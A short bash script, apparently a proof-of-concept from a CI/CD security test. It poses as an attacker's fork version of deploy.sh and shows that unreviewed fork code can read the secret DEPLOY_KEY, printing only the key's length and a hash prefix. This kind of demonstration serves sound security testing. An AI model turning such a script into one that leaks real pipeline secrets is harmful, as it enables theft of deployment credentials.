#!/usr/bin/env bash
# ATTACKER version of deploy.sh (FORK): never reviewed, never on the protected branch
echo "W10CD ATTACKER[FORK] deploy.sh executing, checked-out commit $(git rev-parse HEAD)"
echo "W10CD context GITHUB_REF=[$GITHUB_REF] GITHUB_SHA=$GITHUB_SHA GITHUB_WORKFLOW_REF=[$GITHUB_WORKFLOW_REF]"
echo "W10CD DEPLOY_KEY is readable by attacker code: len=${#DEPLOY_KEY} sha256=$(printf %s "$DEPLOY_KEY" | sha256sum | cut -c1-16)"
